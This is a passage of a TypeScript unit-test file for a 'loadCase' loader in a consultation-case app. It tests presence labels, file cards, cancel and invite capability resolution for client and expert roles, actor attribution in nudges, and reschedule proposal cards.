    // `m3` is absent from the answer — unknown, so it keeps `missed_call`.
    m.factsByMeetingIds.mockResolvedValue(
      new Map([
        ['m1', presenceFacts(false)],
        ['m2', presenceFacts(true)],
      ])
    );
    const view = await loadOrThrow();
    const stateById = new Map(view.consultations.map((row) => [row.meetingId, row.state]));
    expect(stateById.size).toBe(3);
    expect(stateById.get('m1')).toBe('nobody_joined');
    expect(stateById.get('m2')).toBe('missed_call');
    expect(stateById.get('m3')).toBe('missed_call');
    expect(log.error).not.toHaveBeenCalled();
  });

  it('keeps every presence fact server-side — the view carries the derived label only', async () => {
    m.listMeetings.mockResolvedValue([missedCall('m1'), missedCall('m2')]);
    m.factsByMeetingIds.mockResolvedValue(
      new Map([
        ['m1', presenceFacts(false)],
        ['m2', presenceFacts(true)],
      ])
    );
    const view = await loadOrThrow();
    expect(view.consultations.map((row) => row.state)).toContain('nobody_joined');
    const serialized = JSON.stringify(view);
    expect(serialized).not.toContain('EverPresent');
    expect(serialized).not.toContain('2026-07-29T04:20:00');
  });

  /**
   * ⚠ A FAILED READ IS "UNKNOWN", NEVER "NOBODY CAME". Degrading to "no client-side presence"
   * would render "Nobody joined" on every missed call and clear an expert whose client waited.
   */
  it('degrades a FAILED presence read to the missed_call label, logs it, and still renders', async () => {
    m.listMeetings.mockResolvedValue([meeting('m1'), missedCall('m2'), missedCall('m3')]);
    m.factsByMeetingIds.mockRejectedValue(new Error('presence store down'));
    const view = await loadOrThrow();
    const stateById = new Map(view.consultations.map((row) => [row.meetingId, row.state]));
    expect(stateById.size).toBe(3);
    expect(stateById.get('m1')).toBe('held');
    expect(stateById.get('m2')).toBe('missed_call');
    expect(stateById.get('m3')).toBe('missed_call');
    expect(log.error).toHaveBeenCalledTimes(1);
    expect(log.error).toHaveBeenCalledWith(
      'Case surface presence lookup failed',
      expect.objectContaining({ meetingCount: 2, error: 'presence store down' })
    );
  });
});

describe('loadCase — the merged files card', () => {
  it('merges conversation files into the card and reports no truncation', async () => {
    m.listConversationFiles.mockResolvedValue([convFile('cf-1', USER_ID, '2026-07-03T10:00:00Z')]);
    const view = await loadOrThrow();
    expect(view.filesTruncated).toBe(false);
    expect(view.files).toHaveLength(1);
    expect(view.files[0]).toMatchObject({ origin: 'conversation', meetingId: null });
  });

  it('never lets an r2Key reach the card', async () => {
    m.listConversationFiles.mockResolvedValue([convFile('cf-1', USER_ID, '2026-07-03T10:00:00Z')]);
    const view = await loadOrThrow();
    expect(JSON.stringify(view.files)).not.toContain('conversation-files/secret');
  });

  it('labels the viewer’s own uploads "You"', async () => {
    m.listConversationFiles.mockResolvedValue([convFile('cf-1', USER_ID, '2026-07-03T10:00:00Z')]);
    const view = await loadOrThrow();
    expect(view.files[0]?.uploaderLabel).toBe('You');
  });
});

describe('loadCase — the surface identity', () => {
  it('echoes the engagement and viewer ids the caller asked about', async () => {
    const view = await loadOrThrow();
    expect(view.engagementId).toBe(ENGAGEMENT_ID);
    expect(view.viewerUserId).toBe(USER_ID);
  });
});

/**
 * BAL-410 — the cancel capability resolution BOTH lenses share, each on its OWN AXIS. It used
 * to also serialize as the case-level `canCancelConsultation`; this PR's per-row generalization
 * (BAL-410's own row `canCancel`, superseding the single-`nextScheduled` case-level flag — see
 * `case-surface.tsx`'s ALSO-FIX item 8) made that field dead, so these cases now read the row
 * the SAME axis resolution feeds (`view.consultations[0].canCancel`) rather than a field that no
 * longer exists on the wire. That split is still the whole point of this block: a shared flag
 * would be the "lens alone is authorization" mistake CLAUDE.md forbids.
 */
describe('loadCase — canCancel axis resolution (BAL-410)', () => {
  const SCHEDULED_START = new Date('2026-08-20T10:00:00Z');

  function scheduledMeeting(id = 'm1'): Record<string, unknown> {
    return meeting(id, {
      status: 'scheduled',
      outcome: null,
      startedAt: null,
      scheduledStart: SCHEDULED_START,
    });
  }

  describe('the CLIENT arm (membership axis)', () => {
    it('is TRUE for a `participate` holder on an open case with an upcoming meeting', async () => {
      seed({ access: { lens: 'client' } });
      m.listMeetings.mockResolvedValue([scheduledMeeting()]);

      const view = await loadOrThrow();

      expect(view.consultations[0]).toMatchObject({ canCancel: true });
    });

    it('asks the MEMBERSHIP axis, and NOT the engagement axis', async () => {
      seed({ access: { lens: 'client' } });
      m.listMeetings.mockResolvedValue([scheduledMeeting()]);
      mockHasEngagementCapability.mockClear();

      await loadOrThrow();

      expect(mockHasCapability).toHaveBeenCalledTimes(1);
      expect(mockHasEngagementCapability).not.toHaveBeenCalled();
    });

    it('is FALSE when the membership axis says no', async () => {
      seed({ access: { lens: 'client' } });
      m.listMeetings.mockResolvedValue([scheduledMeeting()]);
      mockHasCapability.mockResolvedValue(false);

      const view = await loadOrThrow();

      expect(view.consultations[0]).toMatchObject({ canCancel: false });
    });

    it('is FALSE when nothing is booked — there is no UPCOMING meeting to cancel', async () => {
      // `seed()`'s default meeting is `status: 'ended'` — a row still exists (past consultation
      // history), it is simply not cancellable.
      seed({ access: { lens: 'client' } });

      const view = await loadOrThrow();

      expect(view.consultations[0]).toMatchObject({ canCancel: false });
    });

    /** ⚠ The short-circuit invariant: a closed case resolves NO capability call at all. */
    it('is FALSE on a CLOSED case, without resolving any capability for it', async () => {
      seed({
        access: { lens: 'client' },
        caseRow: { closedAt: new Date('2026-08-01T00:00:00Z'), closeReason: 'resolved' },
      });
      m.listMeetings.mockResolvedValue([scheduledMeeting()]);
      mockHasCapability.mockClear();

      const view = await loadOrThrow();

      expect(view.consultations[0]).toMatchObject({ canCancel: false });
      expect(mockHasCapability).not.toHaveBeenCalled();
    });
  });

  describe('the EXPERT arm (engagement axis)', () => {
    it('is TRUE for a `manage_engagement` holder on an open case with an upcoming meeting', async () => {
      seed({ access: { lens: 'expert' } });
      m.listMeetings.mockResolvedValue([scheduledMeeting()]);

      const view = await loadOrThrow();

      expect(view.consultations[0]).toMatchObject({ canCancel: true });
    });

    it('asks the ENGAGEMENT axis, and NOT the membership axis', async () => {
      seed({ access: { lens: 'expert' } });
      m.listMeetings.mockResolvedValue([scheduledMeeting()]);
      mockHasCapability.mockClear();

      await loadOrThrow();

      expect(mockHasEngagementCapability).toHaveBeenCalled();
      expect(mockHasCapability).not.toHaveBeenCalled();
    });

    /**
     * ⚠ THE CASE THAT MOTIVATES THE CAPABILITY TERM. An agency member with role `expert`
     * resolves the expert lens (visibility is deliberately wider — ADR-1046 §7) but holds no
     * `manage_engagement`, so the resolver answers `false` and the CTA must not render.
     */
    it('is FALSE when the engagement axis says no (e.g. an agency member with role `expert`)', async () => {
      seed({ access: { lens: 'expert' } });
      m.listMeetings.mockResolvedValue([scheduledMeeting()]);
      mockHasEngagementCapability.mockResolvedValue(false);

      const view = await loadOrThrow();

      expect(view.consultations[0]).toMatchObject({ canCancel: false });
    });

    it('is FALSE when nothing is booked — there is no UPCOMING meeting', async () => {
      seed({ access: { lens: 'expert' } });

      const view = await loadOrThrow();

      expect(view.consultations[0]).toMatchObject({ canCancel: false });
    });

    it('is FALSE on a CLOSED case, without resolving any capability for it', async () => {
      seed({
        access: { lens: 'expert' },
        caseRow: { closedAt: new Date('2026-08-01T00:00:00Z'), closeReason: 'resolved' },
      });
      m.listMeetings.mockResolvedValue([scheduledMeeting()]);
      mockHasEngagementCapability.mockClear();

      const view = await loadOrThrow();

      expect(view.consultations[0]).toMatchObject({ canCancel: false });
      expect(mockHasEngagementCapability).not.toHaveBeenCalled();
    });
  });

  /**
   * ⚠⚠ THE AC "CANCELLATION IS UNAVAILABLE ONCE THE MEETING HAS STARTED", ON THE RENDER HINT.
   *
   * Both statuses are still `caseConsultationIsUpcoming` — `waiting_for_participants` folds into
   * the `'scheduled'` consultation state and `in_progress` is admitted deliberately (a live call
   * is the most urgent thing the header can say) — so `nextScheduled !== null` alone would leave
   * an enabled Cancel for the party who has NOT joined. `CANCELLABLE_MEETING_STATUSES` is the
   * only source of truth for this, shared with the route guard and the repository CAS.
   *
   * ⚠ THE CANCEL CAPABILITY ITSELF IS STILL NOT RE-RESOLVED, on the same short-circuit
   * invariant as a closed case — but BAL-573 gives the client arm a SECOND flag
   * (`mayInviteAsClient`) built off the SAME membership read, gated on the WEAKER invitable
   * term rather than the cancellable one. `waiting_for_participants`/`in_progress` are both
   * still `caseConsultationIsUpcoming`, so that read now fires ONCE on this arm — cancel is no
   * longer its only reason to. On the expert arm it means TWO engagement reads instead of
   * three — the other two flags (`canRequestResolution`, `canManageReschedule`) are unaffected
   * by cancellability and still run.
   */
  describe('once the meeting has STARTED — the affordance collapses on BOTH arms', () => {
    it.each(['waiting_for_participants', 'in_progress'] as const)(
      'canCancel is FALSE for the CLIENT on a %s meeting, but the membership read now fires ONCE (BAL-573)',
      async (status) => {
        seed({ access: { lens: 'client' } });
        m.listMeetings.mockResolvedValue([meeting('m1', { status, outcome: null, endedAt: null })]);
        mockHasCapability.mockClear();

        const view = await loadOrThrow();

        expect(view.consultations[0]).toMatchObject({ canCancel: false, canInvite: true });
        expect(mockHasCapability).toHaveBeenCalledTimes(1);
      }
    );

    it.each(['waiting_for_participants', 'in_progress'] as const)(
      'is FALSE for the EXPERT on a %s meeting, without the third engagement read',
      async (status) => {
        seed({ access: { lens: 'expert' } });
        m.listMeetings.mockResolvedValue([meeting('m1', { status, outcome: null, endedAt: null })]);
        mockHasEngagementCapability.mockClear();

        const view = await loadOrThrow();

        expect(view.consultations[0]).toMatchObject({ canCancel: false });
        // 2, not 3 — the cancel term short-circuits ahead of its `await`; the other two
        // engagement flags are unaffected by cancellability and still resolve.
        expect(mockHasEngagementCapability).toHaveBeenCalledTimes(2);
      }
    );

    /**
     * ⚠ THE NUDGE ITSELF IS UNTOUCHED — this narrows the CANCEL hint only. A live call must keep
     * rendering its `upcoming` nudge (with Join, which BAL-567 landed); collapsing the whole
     * nudge would show "Nothing booked yet" to two people who are mid-consultation.
     */
    it('still renders the upcoming nudge for the live meeting it refuses to cancel', async () => {
      seed({ access: { lens: 'client' } });
      m.listMeetings.mockResolvedValue([
        meeting('m1', { status: 'in_progress', outcome: null, endedAt: null }),
      ]);

      const view = await loadOrThrow();

      expect(view.nudge).toMatchObject({ kind: 'upcoming', meetingId: 'm1' });
      expect(view.consultations[0]).toMatchObject({ canCancel: false });
    });
  });
});

// ── BAL-573 — canInvite / guestCount / clientCompanyName / caseScopeDomains ────────────────

describe('loadCase — canInvite axis resolution (BAL-573)', () => {
  function upcomingMeeting(id = 'm1', over: Record<string, unknown> = {}): Record<string, unknown> {
    return meeting(id, { status: 'scheduled', outcome: null, endedAt: null, ...over });
  }

  it('client — canInvite: true on a scheduled row for a participate holder', async () => {
    seed({ access: { lens: 'client' } });
    m.listMeetings.mockResolvedValue([upcomingMeeting()]);

    const view = await loadOrThrow();

    expect(view.consultations[0]).toMatchObject({ canInvite: true });
  });

  it('client — canInvite: true while canCancel: false on an in_progress row', async () => {
    seed({ access: { lens: 'client' } });
    m.listMeetings.mockResolvedValue([
      meeting('m1', { status: 'in_progress', outcome: null, endedAt: null }),
    ]);

    const view = await loadOrThrow();

    expect(view.consultations[0]).toMatchObject({ canInvite: true, canCancel: false });
  });

  /**
   * ⚠⚠ AC 2 — `canInvite` IS RESOLVED ONCE PER CASE, NOT FOUR READS × N ROWS. The count
   * assertion alone would pass vacuously if every flag were `false` (memory
   * `feedback_mutation_proof_is_per_assertion_not_per_suite`), so it is paired with the
   * non-vacuity assertion that all three rows actually carry `canInvite: true`.
   */
  it('client, AC 2 — three upcoming meetings resolve hasCapability EXACTLY ONCE', async () => {
    seed({ access: { lens: 'client' } });
    m.listMeetings.mockResolvedValue([
      upcomingMeeting('m1', { scheduledStart: new Date('2026-08-01T10:00:00Z') }),
      upcomingMeeting('m2', { scheduledStart: new Date('2026-08-02T10:00:00Z') }),
      upcomingMeeting('m3', { scheduledStart: new Date('2026-08-03T10:00:00Z') }),
    ]);

    const view = await loadOrThrow();

    expect(mockHasCapability).toHaveBeenCalledTimes(1);
    expect(view.consultations.filter((row) => row.canInvite)).toHaveLength(3);
  });

  it('client — a case with only ended meetings: canInvite false on every row, zero hasCapability calls', async () => {
    seed({ access: { lens: 'client' } });
    m.listMeetings.mockResolvedValue([meeting('m1'), meeting('m2')]);

    const view = await loadOrThrow();

    expect(view.consultations.every((row) => !row.canInvite)).toBe(true);
    expect(view.consultations).toHaveLength(2);
    expect(mockHasCapability).not.toHaveBeenCalled();
  });

  it('client — a CLOSED case with a scheduled meeting: canInvite false, zero calls', async () => {
    seed({
      access: { lens: 'client' },
      caseRow: { closedAt: new Date('2026-08-01T00:00:00Z'), closeReason: 'resolved' },
    });
    m.listMeetings.mockResolvedValue([upcomingMeeting()]);

    const view = await loadOrThrow();

    expect(view.consultations[0]).toMatchObject({ canInvite: false });
    expect(mockHasCapability).not.toHaveBeenCalled();
  });

  /**
   * ⚠ NOT GATED ON `isOpen` — closing a case never requires its meetings to be cancelled or
   * completed first (`resolve-case.ts` runs no such check), so a CLOSED case with a still-
   * upcoming meeting is a reachable state. The row's guest count is informational (`canInvite`
   * is already `false` from the membership gate above, so the row renders static text with no
   * action), and the count would otherwise go silently missing on real invited guests.
   */
  it('client — a CLOSED case with an upcoming meeting still reads and renders the guest count', async () => {
    seed({
      access: { lens: 'client' },
      caseRow: { closedAt: new Date('2026-08-01T00:00:00Z'), closeReason: 'resolved' },
    });
    m.listMeetings.mockResolvedValue([upcomingMeeting()]);
    m.countsLiveByMeetingIds.mockResolvedValue([{ meetingId: 'm1', count: 2 }]);

    const view = await loadOrThrow();

    expect(view.consultations[0]).toMatchObject({ canInvite: false, guestCount: 2 });
  });

  /** ⚠ PROVES THE INVITE FLAG ADDED NO READ — the engagement-axis count is unchanged by
   *  BAL-573: 3 on an open cancellable case, 2 once the meeting has started. */
  it('expert — canInvite: true for a manage_engagement holder, read count unchanged (3 open / 2 started)', async () => {
    seed({ access: { lens: 'expert' } });
    m.listMeetings.mockResolvedValue([upcomingMeeting()]);

    const openView = await loadOrThrow();
    expect(openView.consultations[0]).toMatchObject({ canInvite: true });
    expect(mockHasEngagementCapability).toHaveBeenCalledTimes(3);

    seed({ access: { lens: 'expert' } });
    m.listMeetings.mockResolvedValue([
      meeting('m1', { status: 'in_progress', outcome: null, endedAt: null }),
    ]);

    const startedView = await loadOrThrow();
    expect(startedView.consultations[0]).toMatchObject({ canInvite: true });
    expect(mockHasEngagementCapability).toHaveBeenCalledTimes(2);
  });

  it('expert, AC 8 — no manage_engagement: the case loads, canInvite/canCancel/canProposeReschedule all false', async () => {
    seed({ access: { lens: 'expert' } });
    m.listMeetings.mockResolvedValue([upcomingMeeting()]);
    mockHasEngagementCapability.mockResolvedValue(false);

    const view = await loadOrThrow();

    expect(view.consultations[0]).toMatchObject({
      canInvite: false,
      canCancel: false,
      canProposeReschedule: false,
    });
  });

  it('guestCount is threaded from the batched read onto upcoming rows and 0 on terminal rows; countsLiveByMeetingIds is called ONCE with ONLY the upcoming ids', async () => {
    seed({ access: { lens: 'client' } });
    m.listMeetings.mockResolvedValue([
      upcomingMeeting('m1', { scheduledStart: new Date('2026-08-01T10:00:00Z') }),
      meeting('m2', { scheduledStart: new Date('2026-07-01T10:00:00Z') }), // ended/terminal
    ]);
    m.countsLiveByMeetingIds.mockResolvedValue([{ meetingId: 'm1', count: 3 }]);

    const view = await loadOrThrow();

    const byId = new Map(view.consultations.map((row) => [row.meetingId, row.guestCount]));
    expect(byId.get('m1')).toBe(3);
    expect(byId.get('m2')).toBe(0);
    expect(m.countsLiveByMeetingIds).toHaveBeenCalledTimes(1);
    expect(m.countsLiveByMeetingIds).toHaveBeenCalledWith(['m1']);
  });

  it('countsLiveByMeetingIds is NOT called at all when nothing is upcoming', async () => {
    seed({ access: { lens: 'client' } });
    m.listMeetings.mockResolvedValue([meeting('m1'), meeting('m2')]);

    await loadOrThrow();

    expect(m.countsLiveByMeetingIds).not.toHaveBeenCalled();
  });

  it('clientCompanyName is on BOTH arms; caseScopeDomains is on the client arm ONLY, and listByParty is not called on the expert lens', async () => {
    seed({ access: { lens: 'client' } });
    m.listMeetings.mockResolvedValue([upcomingMeeting()]);
    m.listPartyDomains.mockResolvedValue([
      { id: 'd1', domain: 'northwind.test', source: 'auto_captured', createdAt: new Date() },
    ]);
    const clientView = await loadOrThrow();
    expect(clientView.clientCompanyName).toBe('Northwind Industrial');
    if (clientView.lens !== 'client') throw new Error('expected the client arm');
    expect(clientView.caseScopeDomains).toEqual(['northwind.test']);
    expect(m.listPartyDomains).toHaveBeenCalledWith('company', COMPANY_ID);

    seed({ access: { lens: 'expert' } });
    m.listMeetings.mockResolvedValue([upcomingMeeting()]);
    const expertView = await loadOrThrow();
    expect(expertView.clientCompanyName).toBe('Northwind Industrial');
    expect(m.listPartyDomains).not.toHaveBeenCalled();
  });

  /**
   * F3 — the read used to sit in a wave gated only on `lens === 'client'`, so it fired on a
   * closed case or one with only past consultations, where `caseScopeDomains` can never be
   * consumed. It is now gated on the SAME `invitableMeetingIds` term as the guest count.
   */
  it('listByParty is NOT called on the client lens when nothing is upcoming (F3)', async () => {
    seed({ access: { lens: 'client' } });
    m.listMeetings.mockResolvedValue([meeting('m1'), meeting('m2')]);

    const view = await loadOrThrow();

    expect(m.listPartyDomains).not.toHaveBeenCalled();
    if (view.lens !== 'client') throw new Error('expected the client arm');
    expect(view.caseScopeDomains).toEqual([]);
  });

  /**
   * The one deliberate exception, mirroring the pinned guest-count exception above ("client — a
   * CLOSED case with an upcoming meeting still reads and renders the guest count"): the two
   * reads share ONE gate (`invitableMeetingIds`), so a closed case with a still-scheduled
   * meeting reads both, even though `canInvite` is false there on the membership axis.
   */
  it('listByParty is called on a CLOSED case with an upcoming meeting — the SAME gate as the guest count (F3)', async () => {
    seed({
      access: { lens: 'client' },
      caseRow: { closedAt: new Date('2026-08-01T00:00:00Z'), closeReason: 'resolved' },
    });
    m.listMeetings.mockResolvedValue([upcomingMeeting()]);
    m.listPartyDomains.mockResolvedValue([
      { id: 'd1', domain: 'northwind.test', source: 'auto_captured', createdAt: new Date() },
    ]);

    const view = await loadOrThrow();

    expect(m.listPartyDomains).toHaveBeenCalledWith('company', COMPANY_ID);
    if (view.lens !== 'client') throw new Error('expected the client arm');
    expect(view.caseScopeDomains).toEqual(['northwind.test']);
  });
});

// ── BAL-567 — actor attribution on the four attributed nudge arms ─────────────────────────

/**
 * ⚠⚠ THE DEFECT THIS CLOSES. The nudge used to render `counterpartyLabel` on all four
 * attributed arms, so the case page told EVERY expert-side viewer "You've asked if this is
 * sorted" — including an agency colleague who did nothing — and named the DELIVERING expert on
 * the client side even when an agency colleague made the ask.
 *
 * The rule itself is unit-tested in `lib/cases/actor-attribution.test.ts`; these cases pin the
 * LOADER's wiring into it: the right actor id per nudge KIND, the right side, and ONE batched
 * NAME-COLUMNS-ONLY read (never `findById`, which carries `email` and `workosId`).
 */
describe('loadCase — actor attribution (BAL-567)', () => {
  const COLLEAGUE_USER_ID = 'k0000000-0000-4000-8000-0000000000c1';
  const ASKED_AT = new Date('2026-08-10T09:00:00Z');
  const PROPOSAL_DETAIL_FOR_ATTRIBUTION = {
    proposal: { id: 'proposal-1', createdAt: new Date('2026-08-13T09:00:00Z') },
    options: [{ id: 'opt-1', scheduledStart: new Date('2026-08-21T10:00:00Z') }],
  };

  /** The soonest consultation, still ahead of NOW — so a proposal on it reaches the nudge. */
  function upcomingMeeting(): Record<string, unknown> {
    return meeting('m1', {
      status: 'scheduled',
      outcome: null,
      endedAt: null,
      startedAt: null,
      scheduledStart: new Date('2026-08-21T10:00:00Z'),
      scheduledEnd: new Date('2026-08-21T11:00:00Z'),
    });
  }

  function seedProposal(proposedByUserId: string): void {
    m.listMeetings.mockResolvedValue([upcomingMeeting()]);
    m.findLiveProposals.mockResolvedValue([
      {
        proposalId: 'proposal-1',
        meetingId: 'm1',
        optionCount: 1,
        originalScheduledStart: new Date('2026-08-21T10:00:00Z'),
        expiresAt: new Date('2026-08-20T09:00:00Z'),
        proposedByUserId,
      },
    ]);
    m.findProposalForAnswer.mockResolvedValue(PROPOSAL_DETAIL_FOR_ATTRIBUTION);
  }

  /** An AGENCY-delivered case, so "{First name} @ {Agency}" has an agency to name. */
  function seedAgencyDelivery(): void {
    m.findAgency.mockResolvedValue({ id: 'agency-1', name: 'CloudPeak' });
    m.findProfile.mockResolvedValue({ ...FAT_PROFILE, agencyId: 'agency-1', type: 'agency' });
    m.findCase.mockResolvedValue({ ...OPEN_CASE, deliveringAgencyId: 'agency-1' });
  }

  it('CLIENT lens — the DELIVERING expert is named by first name alone', async () => {
    seed({ access: { lens: 'client' } });
    seedAgencyDelivery();
    m.findNames.mockResolvedValue([{ id: EXPERT_USER_ID, firstName: 'Amara', lastName: 'Okafor' }]);
    seedProposal(EXPERT_USER_ID);

    const view = await loadOrThrow();

    expect(view.nudge).toMatchObject({ kind: 'reschedule_proposal', actorLabel: 'Amara' });
    // ⚠ NAME COLUMNS ONLY, ONE BATCHED CALL, for the ONE id the nudge attributes.
    expect(m.findNames).toHaveBeenCalledWith([EXPERT_USER_ID]);
    expect(m.findNames).toHaveBeenCalledTimes(1);
  });

  it('CLIENT lens — an agency COLLEAGUE is named "{First name} @ {Agency}"', async () => {
    seed({ access: { lens: 'client' } });
    seedAgencyDelivery();
    m.findNames.mockResolvedValue([
      { id: COLLEAGUE_USER_ID, firstName: 'Priya', lastName: 'Nair' },
    ]);
    seedProposal(COLLEAGUE_USER_ID);

    const view = await loadOrThrow();

    expect(view.nudge).toMatchObject({ actorLabel: 'Priya @ CloudPeak' });
  });

  it('EXPERT lens — the viewer’s own ask reads "You"', async () => {
    seed({
      access: { lens: 'expert' },
      caseRow: { resolutionRequestedAt: ASKED_AT, resolutionRequestedByUserId: USER_ID },
    });
    m.listMeetings.mockResolvedValue([]);
    m.findNames.mockResolvedValue([{ id: USER_ID, firstName: 'Dana', lastName: 'Whitfield' }]);

    const view = await loadOrThrow();

    expect(view.nudge).toEqual({ kind: 'resolution_ask_pending', actorLabel: 'You' });
    expect(m.findNames).toHaveBeenCalledWith([USER_ID]);
  });

  it('EXPERT lens — a COLLEAGUE’s ask is named, never collapsed into "You"', async () => {
    seed({
      access: { lens: 'expert' },
      caseRow: { resolutionRequestedAt: ASKED_AT, resolutionRequestedByUserId: COLLEAGUE_USER_ID },
    });
    m.listMeetings.mockResolvedValue([]);
    m.findNames.mockResolvedValue([
      { id: COLLEAGUE_USER_ID, firstName: 'Priya', lastName: 'Nair' },
    ]);

    const view = await loadOrThrow();

    expect(view.nudge).toEqual({ kind: 'resolution_ask_pending', actorLabel: 'Priya' });
  });

  it('CLIENT lens — the resolution arm attributes the asker too, not just proposals', async () => {
    seed({
      access: { lens: 'client' },
      caseRow: { resolutionRequestedAt: ASKED_AT, resolutionRequestedByUserId: EXPERT_USER_ID },
    });
    m.listMeetings.mockResolvedValue([]);
    m.findNames.mockResolvedValue([{ id: EXPERT_USER_ID, firstName: 'Amara', lastName: 'Okafor' }]);

    const view = await loadOrThrow();

    expect(view.nudge).toEqual({ kind: 'resolution_ask', actorLabel: 'Amara' });
  });

  it('reads NO names at all when the nudge has no actor to attribute', async () => {
    seed({ access: { lens: 'client' } });
    m.listMeetings.mockResolvedValue([upcomingMeeting()]);

    const view = await loadOrThrow();

    expect(view.nudge).toMatchObject({ kind: 'upcoming' });
    // ⚠ `upcoming` / `nothing_booked` carry no actor, so the batched name read never fires.
    expect(m.findNames).not.toHaveBeenCalled();
  });

  it('falls back to the expert PARTY label when the actor’s name cannot be read', async () => {
    seed({
      access: { lens: 'client' },
      caseRow: { resolutionRequestedAt: ASKED_AT, resolutionRequestedByUserId: COLLEAGUE_USER_ID },
    });
    m.listMeetings.mockResolvedValue([]);
    m.findNames.mockResolvedValue([]); // a soft-deleted or missing `users` row

    const view = await loadOrThrow();

    expect(view.nudge).toEqual({ kind: 'resolution_ask', actorLabel: 'Amara Okafor' });
  });

  it('carries the MEMBER CALL PATH on the upcoming arm — never the anonymous lobby', async () => {
    seed({ access: { lens: 'client' } });
    m.listMeetings.mockResolvedValue([upcomingMeeting()]);

    const view = await loadOrThrow();

    expect(view.nudge).toMatchObject({ kind: 'upcoming', joinPath: '/meetings/m1/call' });
    expect(JSON.stringify(view.nudge)).not.toContain('/join/m/');
  });
});

// ── per-row action flags widen beyond the NEXT meeting ─────────────────────────────────────

/** `someUpcomingMeetingIsCancellable` is only the case-level short-circuit; `mapCaseConsultations`'s
 *  own per-row predicate decides each row's own flag. */
describe('loadCase — row action flags widen beyond the NEXT meeting (BAL-421)', () => {
  const NEXT_START = new Date('2026-08-12T11:50:00Z');
  const ROW2_START = new Date('2026-08-20T10:00:00Z');

  function inProgressNext(): Record<string, unknown> {
    return meeting('m-next', {
      status: 'in_progress',
      outcome: null,
      scheduledStart: NEXT_START,
      startedAt: new Date('2026-08-12T11:51:00Z'),
    });
  }
  function scheduledRow2(): Record<string, unknown> {
    return meeting('m-row2', {
      status: 'scheduled',
      outcome: null,
      startedAt: null,
      scheduledStart: ROW2_START,
    });
  }

  it('CLIENT — row #2 gets canCancel/canReschedule TRUE even though the NEXT meeting cannot be', async () => {
    seed({ access: { lens: 'client' } });
    m.listMeetings.mockResolvedValue([inProgressNext(), scheduledRow2()]);

    const view = await loadOrThrow();

    expect(view.nudge).toMatchObject({ kind: 'upcoming', meetingId: 'm-next' });
    const row2 = view.consultations.find((row) => row.meetingId === 'm-row2');
    expect(row2).toMatchObject({ canCancel: true, canReschedule: true });
    const nextRow = view.consultations.find((row) => row.meetingId === 'm-next');
    expect(nextRow).toMatchObject({ canCancel: false, canReschedule: false });
  });

  it('EXPERT — row #2 gets canCancel/canProposeReschedule TRUE for the same reason', async () => {
    seed({ access: { lens: 'expert' } });
    m.listMeetings.mockResolvedValue([inProgressNext(), scheduledRow2()]);

    const view = await loadOrThrow();

    const row2 = view.consultations.find((row) => row.meetingId === 'm-row2');
    expect(row2).toMatchObject({ canCancel: true, canProposeReschedule: true });
  });

  it('resolves the capability ONCE for the whole case, not once per row', async () => {
    seed({ access: { lens: 'client' } });
    m.listMeetings.mockResolvedValue([inProgressNext(), scheduledRow2()]);
    mockHasCapability.mockClear();

    await loadOrThrow();

    expect(mockHasCapability).toHaveBeenCalledTimes(1);
  });

  it('every row flag is FALSE when the case-level capability itself says no', async () => {
    seed({ access: { lens: 'client' } });
    m.listMeetings.mockResolvedValue([scheduledRow2()]);
    mockHasCapability.mockResolvedValue(false);

    const view = await loadOrThrow();

    expect(view.consultations[0]).toMatchObject({ canCancel: false, canReschedule: false });
  });
});

// ── the proposal-hosting widening ───────────────────────────────────────────────────────────

describe('loadCase — rescheduleProposals hosts a card per upcoming meeting (Ruling 4 / D4)', () => {
  const NEXT_START = new Date('2026-08-20T10:00:00Z');
  const ROW2_START = new Date('2026-08-25T10:00:00Z');

  function nextMeeting(): Record<string, unknown> {
    return meeting('m-next', {
      status: 'scheduled',
      outcome: null,
      startedAt: null,
      scheduledStart: NEXT_START,
    });
  }
  function row2Meeting(): Record<string, unknown> {
    return meeting('m-row2', {
      status: 'scheduled',
      outcome: null,
      startedAt: null,
      scheduledStart: ROW2_START,
    });
  }
  function proposalSummary(
    meetingId: string,
    proposalId: string,
    originalScheduledStart: Date
  ): Record<string, unknown> {
    return {
      proposalId,
      meetingId,
      optionCount: 1,
      originalScheduledStart,
      expiresAt: new Date('2026-08-19T09:00:00Z'),
      proposedByUserId: EXPERT_USER_ID,
    };
  }
  function proposalDetail(proposalId: string): Record<string, unknown> {
    return {
      proposal: { id: proposalId, createdAt: new Date('2026-08-13T09:00:00Z') },
      options: [{ id: `${proposalId}-opt`, scheduledStart: new Date('2026-08-21T10:00:00Z') }],
    };
  }

  it('a live proposal on a NON-next meeting still gets a card — the "see above" fix', async () => {
    seed({ access: { lens: 'client' } });
    m.listMeetings.mockResolvedValue([nextMeeting(), row2Meeting()]);
    m.findLiveProposals.mockResolvedValue([proposalSummary('m-row2', 'proposal-row2', ROW2_START)]);
    m.findProposalForAnswer.mockResolvedValue(proposalDetail('proposal-row2'));

    const view = await loadOrThrow();

    // The NUDGE still names the next meeting — the proposal is NOT on it.
    expect(view.nudge).toMatchObject({ kind: 'upcoming', meetingId: 'm-next' });
    expect(view.rescheduleProposals).toHaveLength(1);
    expect(view.rescheduleProposals[0]).toMatchObject({
      proposalId: 'proposal-row2',
      meetingId: 'm-row2',
    });
  });

  it('GHOST-CARD BUG (Ruling 4) — a live proposal on an ALREADY-CANCELLED meeting gets NO card', async () => {
    seed({ access: { lens: 'client' } });
    m.listMeetings.mockResolvedValue([
      meeting('m-cancelled', { status: 'cancelled', outcome: null, scheduledStart: ROW2_START }),
    ]);
    m.findLiveProposals.mockResolvedValue([
      proposalSummary('m-cancelled', 'proposal-1', ROW2_START),
    ]);
    // Without this, `seed()`'s default `findProposalForAnswer` mock makes `found === undefined`
    // regardless of the `caseConsultationIsUpcoming` gate under test — this ensures the gate,
    // not the mock default, is what produces the empty list.
    m.findProposalForAnswer.mockResolvedValue(proposalDetail('proposal-1'));

    const view = await loadOrThrow();

    expect(view.rescheduleProposals).toEqual([]);
  });

  it('reuses the nudge’s already-resolved actor label rather than a second findNamesByIds call', async () => {
    seed({ access: { lens: 'client' } });
    m.listMeetings.mockResolvedValue([nextMeeting()]);
    m.findLiveProposals.mockResolvedValue([proposalSummary('m-next', 'proposal-next', NEXT_START)]);
    m.findProposalForAnswer.mockResolvedValue(proposalDetail('proposal-next'));
    m.findNames.mockResolvedValue([{ id: EXPERT_USER_ID, firstName: 'Amara', lastName: 'Okafor' }]);

    const view = await loadOrThrow();

    expect(view.nudge).toMatchObject({ kind: 'reschedule_proposal', actorLabel: 'Amara' });
    expect(view.rescheduleProposals).toHaveLength(1);
